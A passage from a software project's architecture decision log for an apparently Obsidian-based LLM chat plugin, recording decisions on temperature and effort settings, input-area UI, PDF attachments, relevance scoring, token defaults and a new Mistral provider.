- **Resume-mode race** (`main.ts`, `cmdResumeConversation`): after the (multi-second) summary-generation await, check the conversation still exists via `conversationStore.getById()` before reactivating it; show a Notice and bail instead of resurrecting a phantom conversation. Applied after both the `"summary"` and `"full"` branches, since the underlying risk (time passing while a modal is open) isn't specific to summary generation.
- **Eviction robustness** (`services/persistence.ts`, `main.ts`): `evictConversations`'s sort now tolerates a missing/invalid `updatedAt` (`(a.updatedAt ?? "").localeCompare(...)`) instead of assuming every record is well-formed, and the eviction call was moved inside `persistData`'s existing try/catch so a future edge case there can't silently break all future saves for the session.
- **Multi-leaf eviction** (same files): `evictConversations`'s third parameter widened from a single `activeId: string | null` to `activeIds: string[]`, collected from every open `PYTHIA_VIEW_TYPE` leaf instead of just the first — Pythia's view can legitimately be open in more than one leaf, and eviction must protect all of them, not just one.
- **Frontmatter merge** (`services/NoteWriter.ts`): `mergeFrontmatterFields` now groups each top-level frontmatter key together with its indented continuation lines (list items, block scalars) into one block before deciding whether to keep it, instead of capturing only the bare `key:` line and silently discarding everything under it. This is reachable directly by LLM tool output (`prepend_note`/`rewrite_note` with multi-line frontmatter), not just manual misuse.
- **Deep-link double-decode** (`main.ts`): the `inject` action's `decodeURIComponent(params.text)` was redundant — Obsidian's protocol handler already decodes URL params — and threw a `URIError` on any text containing a bare `%` (e.g. "50% off"), a common realistic input. Removed; `params.text` is used as-is.
- **Summary stale-conversation race** (`sidebar.ts`, `onGenerateSummary`): the UI side effects (`renderHeader()`, `updateSummaryBar()`, `toggleSummaryPanel()`) now only run `if (this.activeConversation?.id === conv.id)`, matching the pattern already established in `sendMessage()`'s completion callback — the summary itself always saves to the right conversation; only the UI reveal is guarded.

**Consequence:** All 7 fixes are behavior-preserving except for the two error paths that now show a Notice where they previously did nothing (resume-race, delete-while-streaming) — that's the intended visible improvement. New regression tests cover the eviction edge cases (malformed `updatedAt`, multi-leaf protection) and the frontmatter merge (list and block-scalar continuation lines, both new-key and existing-key cases). `sidebar.ts`/`main.ts` fixes have no dedicated unit-test suite (consistent with the rest of this codebase) and are verified by build/lint/test plus a documented manual-check list.

---

### ADR-036 — Per-conversation temperature is user-editable after creation; fork carries it over

**Status:** Active

**Context:** A user request to "allow setting temperature per template, overriding the default" turned out to already be fully implemented (ADR-024): `PythiaTemplate.temperature` is parsed and validated by `TemplateLoader.ts`, and every template-driven conversation-creation call site in `main.ts` already copies it onto the new `Conversation.temperature`, resolved by both providers as `conversation.temperature ?? settings.temperature`. Investigating this surfaced two related gaps: `cmdForkConversation` copied `provider`/`model`/`maxTokens` from the source conversation but not `temperature`, so forking silently reverted to the global default; and there was no UI to view or change a conversation's `temperature` after creation at all — it was fixed forever at creation time from template/global settings.

**Decision:** `cmdForkConversation` (`main.ts`) now also assigns `conv.temperature = source.temperature;`, the same idiom already used for the template-driven paths (`temperature` isn't a `createConversation()` constructor parameter, unlike `maxTokens`, so it's always set as a separate post-creation assignment — this was simply the one call site missing it). `suggest/ConversationSettingsModal.ts` (opened via the model badge) gains a third field alongside provider/model: a temperature text input, blank meaning "use the global default." Following this modal's existing convention, the value is only committed on the Save button click (not per-keystroke like the global settings tab). On Save, an out-of-range or non-numeric value shows `new Notice(t("invalidTemperature"))` and keeps the modal open with the input unchanged, rather than silently discarding it — a deliberate improvement over the equivalent field in `settings.ts`, which was flagged in the prior audit round as silently dropping invalid input with no feedback (still open there; not fixed by this ADR, but this new field was built correctly from the start rather than copying the known-bad pattern).

**Consequence:** Temperature can now be changed on any existing conversation, not just fixed at creation time from a template or the global default. Forking preserves whatever temperature the source conversation had. No test coverage added — `ConversationSettingsModal.ts` and `main.ts` have no dedicated unit-test suite, consistent with the rest of the modal/command-handler layer in this codebase; verified via build/lint/test plus a manual checklist.

---

### ADR-037 — Temperature slider replaces text input; collapsible input area

**Status:** Active for the temperature slider; the collapsible input area is withdrawn by ADR-263

**Context:** Two follow-up UX requests on the work from ADR-036. First, the temperature text field required typing a number and clicking Save, with a `Notice` on invalid input (`invalidTemperature`) — the user asked for a slider instead, defaulting to the effective value already in use elsewhere (`conversation.temperature ?? settings.temperature`). Second, there was no way to reclaim vertical space from the input area for the chat scroll area; three collapse patterns already existed in this codebase for other UI (the summary panel's class-toggle, long-message bubble collapse, navigator sections) but none for the input area itself.

**Decision:** `ConversationSettingsModal`'s temperature field is now a `SliderComponent` (`Setting.addSlider`, range 0–1, step 0.05, `setDynamicTooltip()`), initialized to `conversation.temperature ?? defaultTemperature ?? 1.0` (`1.0` being the real API default both providers fall back to when nothing is set — used only to position the slider, never written unless the user acts). The modal's constructor gained a `defaultTemperature?: number` parameter so it can compute this without reaching into `plugin.settings` itself; the sidebar's call site passes `this.plugin.settings.temperature`. Unlike an earlier draft that persisted on every drag, the slider follows the same draft-until-Save convention as provider/model in this same modal: dragging only updates a local variable, and the existing Save button assigns it to `conversation.temperature` alongside provider/model in one `onSave` call; Cancel discards it like any other field in the modal. Because a slider cannot produce invalid input, the `invalidTemperature` Notice/validation path was removed along with its now-dead i18n key.

For the input area, the user chose to mirror the summary panel's pattern exactly rather than a partial collapse (textarea only) or an animated resize: the whole `.p-input-area` (textarea + toolbar) collapses to a thin clickable bar via `toggleClass("collapsed", ...)`, an instant CSS `display` swap with no transition — consistent with the summary panel's precedent, not the textarea's separate animated-height precedent, since this is a whole-section collapse rather than a content resize. A single toggle icon button (Obsidian's `arrow-down`, via `setIcon`) sits in the toolbar to collapse; the same icon is reused (not swapped to a chevron) on the thin bar's expand button, so the control reads as one consistent affordance in both states rather than two different icons for what is the same action in reverse. `inputAreaCollapsed` is an ephemeral view-level field — like `summaryPanelOpen` — but deliberately does *not* reset on conversation switch, since it's a screen-real-estate preference independent of which conversation is open, not conversation state.

**Consequence:** Setting temperature is now a direct-manipulation slider consistent with the rest of the modal's Save/Cancel semantics, with one fewer invalid-input error path to maintain. The chat scroll area can be given significantly more vertical space on demand, with the collapse state persisting across conversation switches for the duration of the session (not across app restarts — it isn't persisted to `data.json`). No new test coverage — `sidebar.ts` and `ConversationSettingsModal.ts` remain outside this codebase's unit-test suite; verified via build/lint/test plus a manual checklist.

---

### ADR-038 — Summary trigger consolidated to the input-area sparkle; regenerate icon replaces the header sparkle

**Status:** Active

**Context:** The header carried its own always-visible sparkle button (`.p-hdr-sparkle`) that duplicated the input-area toolbar's sparkle (`toolbarSparkleBtn`) — both triggered `onGenerateSummary()`, and the header one additionally toggled the panel open/closed once a summary existed. This duplication predates this session's ADRs; it also stood in the way of a clean answer to "how do I look at the current summary vs. start a new one," since both buttons did the same overloaded thing (generate-or-toggle) with no dedicated regenerate affordance once a summary already existed.

**Decision:** The header sparkle button (`headerSparkleEl`, `.p-hdr-sparkle`) is removed entirely, along with its now-dead CSS (`.p-hdr-sparkle`/`.p-hdr-sparkle-active`). The input-area toolbar sparkle (`toolbarSparkleBtn`) becomes the single entry point and now carries the exact generate-or-toggle logic the header button used to have: no summary yet → `onGenerateSummary()` runs and auto-opens the panel on success (unchanged); a summary already exists → `toggleSummaryPanel()` opens (or re-closes) the panel showing whatever was last generated, without triggering a new LLM call. Starting a fresh summary once one exists is now a dedicated action: `updateSummaryBar()` renders a small refresh button (`.p-summary-refresh`, Obsidian's `refresh-cw` icon, 16×16px) next to the summary timestamp inside the open panel body, wired to the same `onGenerateSummary()`. Both the toolbar sparkle and this new refresh button share the existing `.p-sparkle-loading` pulse class during generation — `onGenerateSummary()` now toggles it on `summaryRefreshBtnEl` (nullable, rebuilt on every `updateSummaryBar()` call) in addition to `toolbarSparkleBtn`, so whichever control the user clicked shows the loading state, and the other stays in sync. The toolbar sparkle's click handler, previously a raw `addEventListener`, was upgraded to `registerDomEvent` while touching this line — a pre-existing violation of the project's event-cleanup rule, fixed opportunistically rather than left in place.

**Consequence:** One button in the input area now owns both "show me the summary" and "make a new one," with a clearly separate control for the latter once a summary exists — no more overloaded double-duty header icon, and no more two buttons doing the same thing. `docs/design.md`'s header and summary-bar component specs are updated to match (the header ASCII diagram drops the sparkle; the summary-bar section documents the toolbar trigger and the refresh icon's exact location). No test coverage added — `sidebar.ts` has no dedicated unit-test suite; verified via build/lint/test plus a manual checklist (generate from empty state auto-opens the panel; toggling with an existing summary opens/closes without a new LLM call; the refresh icon regenerates in place and shows the shared loading state).

---

### ADR-039 — Input-area minimize reworked: persistent toolbar, reference row folded in, expand-and-act icons

**Status:** Withdrawn by ADR-263

**Context:** Last session's collapsible input area (ADR-037) had three gaps once the user tried it in practice. First, "minimize the whole input area" was meant to include the reference/attached-notes row (`.p-ref-row`, the context-note pills shown above the textarea) — but that row is a separate sibling element with its own independent visibility logic, and stayed visible even when the input area collapsed. Second, collapsing hid the entire toolbar behind a single generic expand button (`.p-input-collapsed-bar`), so none of the toolbar's actions (attach/save/sparkle/optimize/template) were reachable without expanding first — the user wanted all of them usable directly from the minimized state, with a click both expanding the input area and firing that icon's action in one step. Third, ADR-037 deliberately reused the same `arrow-down` glyph for both collapse and expand; the user now wants a directional pair instead.

**Decision:** The two-row design from ADR-037 (a full toolbar for expanded, a separate `.p-input-collapsed-bar` for collapsed) is replaced with **one persistent toolbar** that stays visible in both states — only `.p-textarea`, `.p-send`, and the reference row hide when collapsed. Because collapsed and expanded now share the literal same toolbar element, icon order is identical in both states with no extra bookkeeping. The toggle button (`inputCollapseBtn`, promoted from a local variable to a field so `toggleInputArea()` can update it) swaps both icon and tooltip on every toggle — `arrow-down`/`minimizeInputTooltip` when expanded, `arrow-up`/`expandInputTooltip` when collapsed — reversing ADR-037's same-icon-both-directions choice now that a distinct expand affordance is wanted. The five action buttons (`attachBtn`, `saveBtn`, `toolbarSparkleBtn`, `optimizeBtnEl`, `applyTemplateBtn`) each call a new `ensureInputExpanded()` helper before their existing logic, so clicking any of them while minimized expands the input area and performs the action in the same click; the toggle button itself is the one exception, staying a pure collapse/expand toggle with no side effect. `attachBtn`/`saveBtn`'s raw `addEventListener` calls were upgraded to `registerDomEvent` while touching this code (a pre-existing violation of the project's event-cleanup rule, same opportunistic fix pattern as ADR-038). The reference row's visibility is no longer split across two independent inline-style writers (`renderReferencePills()` and, previously, nothing for the collapse case); a new `referenceRowHasEntries` field plus `updateReferenceRowVisibility()` compute it from both conditions (`hasEntries && !collapsed`) in one place, called from both `renderReferencePills()` and `toggleInputArea()`, avoiding a CSS specificity fight between class-based collapse state and the row's existing entries-based inline `style.display`.

**Consequence:** Minimizing the input area now genuinely reclaims the reference row's space too, not just the textarea. Every toolbar action stays one click away even when minimized, instead of requiring an expand-then-click round trip. No new i18n keys — `minimizeInputTooltip`/`expandInputTooltip` already existed from ADR-037 and are now actually used for both directions instead of being fixed one-per-button. No test coverage added — `sidebar.ts` remains outside this codebase's unit-test suite; verified via build/lint/test plus a manual checklist (attach a note, collapse — pill row disappears with the textarea and Send; click any action icon while collapsed — expands and fires immediately; toggle icon itself only expands, no side action; icon is `arrow-down` expanded / `arrow-up` collapsed; expanding again restores the reference row only if it still has entries).

---

### ADR-040 — `effort` added as a first-class parameter; temperature/effort UI gating extended to both settings surfaces

**Status:** Active

**Context:** #86 fixed live 400s caused by sending `temperature` to models that reject it outright, but the fix was backend-only — the settings tab and conversation modal still showed the temperature control as fully active on those models, silently no-opping the user's input with no explanation. Separately, the same newer models (plus OpenAI's o-series reasoning models) support an `effort` parameter controlling reasoning depth — a different axis from temperature, and the closest thing either provider offers as a steering knob on models where temperature is gone. The request was to (1) make temperature visibly inactive when unsupported, and (2) add `effort` as a global setting + template-frontmatter override, for both providers, with the same treatment.

**Decision:** `effort` follows the exact override-layering `temperature` already has: `PythiaSettings.effort` (global default) → `PythiaTemplate.effort` (frontmatter) → `Conversation.effort` (per-conversation), propagated at the same 6 call sites `temperature` is (`main.ts` ×4, `sidebar.ts` ×1, plus the fork-copy site). The real API scale differs by model — Anthropic's newest models support `low`/`medium`/`high`/`xhigh`/`max`, older effort-capable Anthropic models cap at `max` without `xhigh`, and OpenAI's o-series caps at `low`/`medium`/`high` — but the app-wide `EffortLevel` type is capped at **`"low"|"medium"|"high"` uniformly**, deliberately sacrificing Anthropic's top two levels so the same value is valid input for both providers with zero mapping/clamping logic anywhere in the codebase. Model-capability gating in `models/knownModels.ts` mirrors the existing `isReasoningModel()`/`supportsTemperature()` pattern: `ANTHROPIC_EFFORT_MODELS`/`supportsEffort()` is an **allow-list** (unlike `ANTHROPIC_NO_TEMPERATURE_MODELS`'s deny-list) since effort is newly-added-for-some rather than removed-for-some; OpenAI's side reuses the existing `isReasoningModel()` gate rather than a new model set, since `reasoning_effort` applies to exactly the o-series models that already reject `temperature` — the two parameters are naturally mutually exclusive per model. `output_config.effort` isn't in the installed `@anthropic-ai/sdk`'s TypeScript types (`0.40.1`, confirmed by direct inspection of `node_modules`); rather than bump the SDK or cast the request literal, `AnthropicService` declares a local `AnthropicStreamParams = Anthropic.MessageStreamParams & { output_config?: {...} }` type and builds the request as a separately-typed `const`, which sidesteps TypeScript's excess-property check (that check only fires on object literals assigned directly into a strictly-typed slot, not on an already-typed variable passed through). OpenAI's `reasoning_effort` needed no such workaround — the installed `openai@6.37.0` SDK already types it natively. For UI gating, both `settings.ts` (global tab) and `suggest/ConversationSettingsModal.ts` (per-conversation) now call Obsidian's `Setting.setDisabled()` — no prior precedent for disabling in either file — wired into the existing provider/model dropdown `onChange` handlers (the settings tab's `addModelSetting()` gained an optional `onAnyChange` callback for this), with a shared `paramUnsupportedSuffix` i18n string appended to the description when disabled. One deliberate asymmetry: the temperature slider always writes its *effective* value back on Save (a slider can't represent "unset"), but the effort dropdown *can*, so it defaults to `conversation.effort ?? ""` (not the effective/resolved value) and only writes a real value if the user explicitly picks one — opening and closing the modal without touching effort does not silently pin the current default onto the conversation, unlike temperature's existing behavior.

**Consequence:** Users get a working, mutually-compatible effort control on both providers with no per-provider value translation to reason about, at the cost of Anthropic's top two effort levels never being reachable through the UI or template frontmatter (an accepted tradeoff, not a bug). Temperature and effort now honestly reflect what a given provider+model combination supports in both places a user configures them, closing the gap #86 left open. The global settings tab's gating is advisory rather than authoritative — it reflects `defaultProvider` + the corresponding `default*Model` setting, not every possible per-conversation override, since a conversation can independently pick a different provider/model. Regression tests added in `tests/knownModels.test.ts` (`supportsEffort`), `tests/AnthropicService.test.ts`, and `tests/OpenAIProvider.test.ts` (effort-gating `describe` blocks mirroring the existing temperature-gating pattern). No test coverage for the UI gating itself — `settings.ts` and `suggest/ConversationSettingsModal.ts` are outside this codebase's unit-test suite (same as prior UI-only ADRs); verified via build/lint/test plus manual-verification notes left for the user (switching provider/model should visibly disable the unsupported control in both places; a template with `effort: high` in frontmatter should land on `conversation.effort`).

---

### ADR-041 — PDFs sent as native document/file content blocks, dispatched by extension

**Status:** Active

**Context:** The user wants to attach a PDF as conversation context — specifically, a template that auto-attaches a PDF (`context_notes: [paper.pdf]`) and asks the model to summarize it. Every attach surface in the codebase (`suggest/FileSuggest.ts`, `ui/InlineSuggest.ts`, `utils.ts`'s `getFilesInFolder`) hardcoded `getMarkdownFiles()`/`.extension === "md"`, and `ContextBuilder.ts` read attached files as text via `vault.read()`, which produces garbage for binary content. Both Claude and GPT have built-in PDF understanding (text + visual layout) reachable through their respective SDKs.

**Decision:** PDFs are sent as native base64 `document` (Anthropic) / `file` (OpenAI) content blocks, not extracted locally — no PDF-parsing library, no PDF-specific chunking strategy, and confirmed by direct inspection of `node_modules` that both installed SDKs (`@anthropic-ai/sdk@0.40.1`, `openai@6.37.0`) already type these blocks natively, needing **zero** type workarounds (unlike `effort`'s `AnthropicStreamParams` intersection in ADR-040). No new persisted types: `Conversation.contextNotes`/`Message.attachedNotes`/`PythiaTemplate.contextNotes` all stay plain vault-path strings, dispatched on `path.toLowerCase().endsWith(".pdf")` at read time — the same "no type-level distinction, sniff at point of use" pattern as `isReasoningModel()`/`supportsEffort()`. `services/TemplateLoader.ts` needed no changes; its frontmatter parsing already accepts any path string unfiltered. A new `services/ContextBuilder.ts` function, `buildAttachedPdfs()`, sits alongside (not inside) `buildAttachedNotesContent()` — the two file kinds are fundamentally different at the wire level (inline text vs. a binary content block), and classifying paths independently means a third attachment kind later touches only one function. `BaseProvider.resolveUserContent()` splits `attachedNotes` by extension once, at the single point both providers funnel through, and returns `pdfAttachments` alongside the existing `userContent`/`systemPrompt`. Each provider splices document/file blocks onto the *last* user message immediately after `loopMessages` is built, deliberately **after** `normalizeMessages` runs — that function's same-role merge does string concatenation (`messageUtils.ts`) and would corrupt or crash on array content; `AnthropicService.ts` already had a same-shape precedent (`loopMessages.push({ role: "assistant", content: finalMsg.content as ... })` in the tool loop), while `OpenAIProvider.ts` needed a narrow cast instead since this is the first array-content message in that file. Base64 encoding (`arrayBufferToBase64()`, new in `services/messageUtils.ts`) is **`Buffer`-free** — chunked `btoa` over a `Uint8Array`, processing 0x8000-byte slices to avoid a call-stack overflow from spreading a huge array into `String.fromCharCode` — because Pythia's manifest sets `isDesktopOnly: false` and Node's `Buffer` is unavailable on Obsidian mobile (`main.ts`'s `legacyDecrypt` already documents this constraint, though that guard falls back to an empty string; PDF attach must actually work on mobile, so there's no equivalent fallback here). A hardcoded `MAX_PDF_FILE_SIZE_BYTES = 20MB` constant in `services/promptConstants.ts` — **not a user setting** — guards against Anthropic's ~32MB request-body cap (base64 inflates raw bytes ~37%, so 20MB raw leaves headroom for the encoded payload plus history/system-prompt/tools in the same request). This deliberately diverges from `maxAttachedNotesTokens`'s warn-not-block pattern (ADR-025): that setting is a soft quality tradeoff, but a PDF over the API's hard size cap will 400 regardless of preference, so oversized PDFs are skipped (with a `Notice`, new `oversizedPdfWarning` locale key) rather than sent and left to fail mid-stream. UI file pickers were widened in three of four places: `suggest/NoteSuggest.ts` gained a `getItems()` override (`getFiles()` filtered to `.md`/`.pdf`) covering both `sidebar.ts` attach call sites; `ui/InlineSuggest.ts`'s `#`-dropdown and `utils.ts`'s `getFilesInFolder()` got the same extension filter. `suggest/FileSuggest.ts`'s base class was deliberately left untouched — it's also used standalone for the prompt-optimizer-template picker (`settings.ts`), which must stay markdown-only since templates are always `.md` files with frontmatter.

**Consequence:** A template can now declare `context_notes: [paper.pdf]` with a "summarize this document" system prompt and get a genuine model-generated summary grounded in the PDF's actual content, with no extraction step to maintain. PDF content is resolved fresh on every send (never persisted as base64), matching how markdown-note content already works. One open item, deliberately not resolved here: whether OpenAI's reasoning models (`o3`/`o3-mini`/`o4-mini`) accept `file`-type content parts in Chat Completions at all has no documented answer available in this environment — no speculative `supportsPdf()` gate was added (unlike `supportsTemperature`/`supportsEffort`, which have documented capability tables); a real 400 there fails cleanly through the existing `onError` path and can be gated the same way if it surfaces. Test coverage: `tests/messageUtils.test.ts` (round-trip + chunk-boundary cases for `arrayBufferToBase64`), `tests/ContextBuilder.test.ts` (new `buildAttachedPdfs` describe block, `MockVault` extended with `readBinary`/binary seeding), `tests/AnthropicService.test.ts`/`tests/OpenAIProvider.test.ts` (new PDF-attachment describe blocks asserting the last message's content becomes an array with a document/file block plus trailing text when a PDF is attached, stays a string when it isn't, and stays a string when the PDF is oversized). Not verified in this headless environment, flagged for the user: whether Claude/GPT actually extracts and reasons over a real PDF's content end-to-end; OpenAI's exact `file_data` wire format (data-URL-prefixed, per public docs — not provable from the SDK's type comments alone); `arrayBufferToBase64`'s behavior in Obsidian's actual mobile WebView; real behavior at the 20MB size boundary.

---

### ADR-042 — Fork now awaits the source's summary before opening; input no longer pre-filled with the selection

**Status:** Active

**Context:** `cmdForkConversation` (`main.ts`) copies a source conversation's `systemPrompt`/`provider`/`model`/`maxTokens`/`temperature`/`effort` onto a new, message-less conversation, but never gave the fork any memory of what preceded it. If the source had no cached `summaryText` yet, forking fired an async, fire-and-forget `generateSummary(source)` call whose result was written only onto the *source* conversation (a caching side effect for future `resumeMode: "summary"`/re-fork use) — never onto the fork itself — and even that landed seconds after the fork had already opened. The user asked for the summary to be guaranteed part of the fork's context from the moment it opens, and separately, for the forked conversation's input box to stop being pre-filled with the text that was selected to trigger the fork.

**Decision:** Summary resolution now happens **before** `createConversation()` runs at all, `await`ed directly in the command handler instead of `.then()`-chained: if `source.summaryText` is already cached, it's copied straight onto the fork with no LLM call; otherwise `generateSummary(source)` is awaited (behind a `Notice(t("generatingSummary"), 0)` loading indicator, the same pattern `onGenerateSummary()` already uses in `sidebar.ts`), the result is cached on `source` as before, and then also assigned onto the new `Conversation` before the first `saveConversations()` call. No new delivery mechanism was needed — `ContextBuilder.buildSystemPrompt()` already includes `conversation.summaryText` in a `<previous_conversation_summary>` tag whenever it's set, independent of `resumeMode`, so setting the field is sufficient. This also let two now-redundant pieces of code be deleted: the async `.then()` block's post-hoc `renderForkBanner()` call and the public `renderForkBanner()` wrapper method on `PythiaSidebarView` itself (now dead — `setActiveConversation()` already triggers a full message rebuild that calls the private `renderForkBannerEl()` unconditionally when `conv.forkedFromId` is set, and `updateSummaryBar()` already runs as part of that same rebuild, so both the banner and the summary bar render correctly on the fork's first paint with no extra glue). Separately, `view.prefillInput(selectedText)` was removed from the end of `cmdForkConversation` — the forked conversation's input box now starts empty. `conv.forkedFromSelection = selectedText` is untouched, since the fork banner's selection excerpt (`renderForkBannerEl`, `sidebar.ts`) is a display concern independent of the compose box.

**Consequence:** Forking a conversation that already has a summary is unchanged — instant, no LLM call. Forking a conversation with messages but no summary yet now blocks on one LLM round trip before the new conversation opens (previously: instant open, summary arrived seconds later) — an explicit, requested tradeoff in exchange for the fork never being contextless even briefly. Forking an empty conversation is unchanged. No new types, settings, or locale keys — `generatingSummary`/`forkSummaryFailed` already existed. No test coverage added — `main.ts`'s command handlers have no dedicated unit-test suite (consistent with ADR-036, the prior fork-related ADR); verified via build/lint/test plus the manual checklist in this session's plan (cached-summary fork opens instantly with the bar already populated; uncached-summary fork shows the loading notice and opens with the bar already populated; empty-conversation fork shows neither; forked input box starts empty while the banner still shows the selection excerpt; a message sent in a forked conversation includes `<previous_conversation_summary>` in the system prompt per the `debugMode` console log).

---

### ADR-043 — Note-chunk/suggestion relevance scoring is IDF-weighted, not flat keyword overlap

**Status:** Active

**Context:** A user attached a 34KB multi-framework reference doc (documenting ~30 different diagram/canvas syntaxes) and asked for a "User Story Map." `ContextBuilder`/`selectRelevantChunks` (ADR-026) correctly identified the note as too large to inline whole and excerpted it down to the highest-scoring ~4,000 characters — but the LLM produced an *Opportunity Canvas* instead, because that section, not the User Story Map section, survived the excerpt. Root cause: `scoreRelevanceTokens()` gave +1 point per query token found anywhere in a candidate, with zero regard for how common that token was. Many of the doc's ~30 framework sections share generic vocabulary ("user," "solution," "outcome," "business"), so a large section built from that shared vocabulary could out-score — or tie and then win a tie-break by document position — the one section that actually matched the single truly distinctive query word ("story"). This is a real, reproducible failure mode of ADR-026's dependency-free heuristic, not a model-quality issue; verified directly against the real document that surfaced it (see Consequence).

**Decision:** Replace the flat keyword-overlap scorer with a smoothed inverse-document-frequency (IDF) weighted one — the same `ln((n+1)/(df+1)) + 1` formula scikit-learn's `TfidfVectorizer(smooth_idf=True)` uses. A query token's contribution to a candidate's score is now scaled by how many of the *other candidates in the same ranking batch* also contain that token: a token present in every candidate (e.g. "user," "canvas") contributes almost nothing since it can't discriminate between them, while a token present in only one or two candidates (e.g. "story") dominates. This is still zero-dependency, zero-I/O, zero-cost, and computed fresh per call from whatever candidate set the caller already has — a refinement of ADR-026's stated direction, not a reversal of it, and explicitly a cheaper alternative to full embeddings/vector search (discussed and deferred separately as too large a change to make speculatively). Because computing document frequency requires the full candidate set up front, `services/noteRelevance.ts`'s single-haystack functions (`scoreRelevance`/`scoreRelevanceTokens`) were replaced outright — not kept alongside — with batch equivalents (`scoreRelevanceWeighted`/`scoreRelevanceTokensWeighted`) that score every haystack in one call and return aligned-by-index results; both of the module's two consumers (`services/noteChunking.ts`'s `selectRelevantChunks`, `ui/InlineSuggest.ts`'s `#` dropdown ranking) migrated to the batch form, so the old functions had no remaining callers and were deleted rather than left as dead code, along with their tests. `tokenize()` itself is unchanged.

**Consequence:** Verified directly against the real document that surfaced the bug: re-running `selectRelevantChunks()` on it with a "build me a User Story Map" query now retains the `type: story` section and excludes `type: opportunity` (previously the reverse). Regression coverage added in `tests/noteChunking.test.ts` reproduces the failure shape generically (several sections sharing generic terms with the query, one section holding the single distinctive term) rather than depending on the specific uploaded file. `ui/InlineSuggest.ts`'s ranking has no dedicated unit-test suite (consistent with the rest of the UI layer); verified manually. This does not close the "true semantic/embedding retrieval" backlog item (engineering-review #50) — IDF weighting is still a bag-of-words heuristic with no notion of synonyms or meaning, just a better-calibrated one; full embeddings remains a distinct, larger follow-up if this proves insufficient in practice.

---

### ADR-044 — `maxTokens` brought to override-layering/UI parity with temperature/effort; default raised and made model-aware

**Status:** Active

**Context:** Investigating "is 4096 a reasonable token budget" surfaced that `maxTokens` was the only per-conversation generation parameter without any UI exposure. `Conversation.maxTokens`/`PythiaTemplate.maxTokens` already existed and were already fully propagated through `main.ts`'s `createConversation()` and every call site (including the fork path) — but there was no `PythiaSettings.maxTokens` global default and no field in either `settings.ts` or `suggest/ConversationSettingsModal.ts`, unlike `temperature`/`effort` which both got full three-level override treatment in ADR-040. The only way to set it at all was `max_tokens:` in a template's frontmatter; any conversation not created from such a template was silently stuck at the hardcoded `DEFAULT_MAX_TOKENS = 4096`. Separately, that default was identified as too conservative for how Pythia is actually used — templates are built to produce long structured output — and specifically risky for OpenAI's reasoning models (`isReasoningModel()`), which spend tokens from this same budget on internal reasoning before producing any visible output, risking a silently truncated or empty reply if the cap is too low.

**Decision:** `maxTokens` now follows the exact override-layering `temperature`/`effort` already have: `PythiaSettings.maxTokens` (global default) → `Conversation.maxTokens` (per-conversation, template-seeded or modal-edited) — resolved as `conversation.maxTokens ?? settings.maxTokens ?? resolveDefaultMaxTokens(model)`. The final fallback is new: `services/promptConstants.ts` raises `DEFAULT_MAX_TOKENS` from 4096 to 8192 and adds `DEFAULT_MAX_TOKENS_REASONING = 16384`, with `resolveDefaultMaxTokens(model)` picking between them via the existing `isReasoningModel()` check — reusing that function rather than introducing a new model-capability table, since the only variation that matters here (which models need a larger safety margin) is exactly what `isReasoningModel()` already identifies. `AnthropicService.ts`'s existing hoisted `const maxTokens = ...` line gained the extra `?? this.settings.maxTokens` step; `OpenAIProvider.ts` previously computed this inline via a duplicated ternary at the point the request object is built (inside the retry loop, once per branch) — this is now hoisted once alongside the already-hoisted `temperature`/`reasoningEffort` computations, matching `AnthropicService.ts`'s pattern and removing the duplication. UI-wise: `settings.ts` gained a global text-input `Setting` (Behaviour section, next to temperature/effort) following temperature's exact shape (blank = unset, validated on change) but validating a positive integer instead of a 0–1 float. `ConversationSettingsModal.ts` gained a per-conversation text-input field (constructor gained a `defaultMaxTokens?: number` parameter, mirroring `defaultTemperature`/`defaultEffort`) that pre-fills with the *effective* resolved value like temperature's slider does — but because it's a text field rather than a slider, it can also represent "no override" by being cleared, closer to effort's flexibility than temperature's fixed-value-only limitation. Deliberately **no** `Setting.setDisabled()` gating was added for `maxTokens`, unlike temperature/effort: every model on both providers accepts some form of output-token cap (`max_tokens` or `max_completion_tokens`, varying only by field *name* via `isReasoningModel()`, which the default resolver already accounts for) — there's no "this model rejects the concept outright" case the way there genuinely is for temperature/effort, so no reactive disabling was needed.

**Consequence:** Every conversation now gets the raised (8192, or 16384 for reasoning models) default unless explicitly overridden, closing the gap where only template-authored conversations could ever move off 4096. Regression tests added in `tests/promptConstants.test.ts` (`resolveDefaultMaxTokens`) and new `maxTokens resolution` describe blocks in `tests/AnthropicService.test.ts`/`tests/OpenAIProvider.test.ts` (mirroring the existing temperature-gating test style) cover all three resolution levels plus the reasoning-model field-name branch. Deliberately out of scope: no per-model output-ceiling table/clamping — real API-side max-output limits do vary by model, but building and maintaining that table is new capability-modeling work beyond what was asked; a value a given model actually rejects surfaces as a normal API error through the existing `onError` path, same as any other invalid request today. No test coverage for the UI fields themselves — `settings.ts`/`ConversationSettingsModal.ts` remain outside this codebase's unit-test suite (consistent with prior UI-only ADRs); verified via build/lint/test plus a manual checklist (global field persists and blank-vs-value round-trips correctly; per-conversation field pre-fills with the effective value and Save writes back a cleared field as `undefined`; a reasoning model with no override actually sends `max_completion_tokens: 16384` per the `debugMode` console log).

---

### ADR-045 — Mistral added as a third LLM provider; two-way-ternary bug class audited and closed

**Status:** Active

**Context:** Pythia's provider abstraction (`LLMRouter`'s `Record<Provider, LLMProvider>`, `BaseProvider`'s six shared `generate*` utility methods) was explicitly built to generalize beyond two providers, but had never actually been exercised with a third. Auditing the codebase before writing any Mistral code surfaced a real, latent bug class: several call sites resolved provider-specific behavior with a **two-way** `provider === "anthropic" ? X : Y` (or `=== "openai"`) ternary rather than an exhaustive check — `main.ts`'s `createConversation()` model-default resolution, `main.ts`'s API-key-presence check, and the temperature/effort availability gating in both `settings.ts` and `ConversationSettingsModal.ts`. Confirmed via `tsc -noEmit` that widening `Provider` to include `"mistral"` does **not** fail the build at any of these sites — a ternary silently falls through to its `else` branch for any value not explicitly checked, so a Mistral conversation would have silently inherited Anthropic's default model and settings-derived UI gating, with no compiler signal and no runtime error until a user noticed the wrong behavior. Only `Record<Provider, X>` object-literal sites (already used by `KNOWN_MODELS`, `LLMRouter.providers`) get caught by the compiler when a union member is added.

Mistral's exact wire-level API details (tool-calling schema, streaming chunk shape, system-role support, whether a reasoning-effort equivalent exists) could not be confirmed from documentation alone — several pages blocked automated fetching — so per the user's explicit direction ("lean first pass"), request-building code was written only after installing the real `@mistralai/mistralai` SDK and reading its actual `.d.ts` types, the same discipline ADR-041 already established for the PDF-attachment types.

**Decision, provider integration:**
- `models/types.ts`: `Provider = "anthropic" | "openai" | "mistral"`.
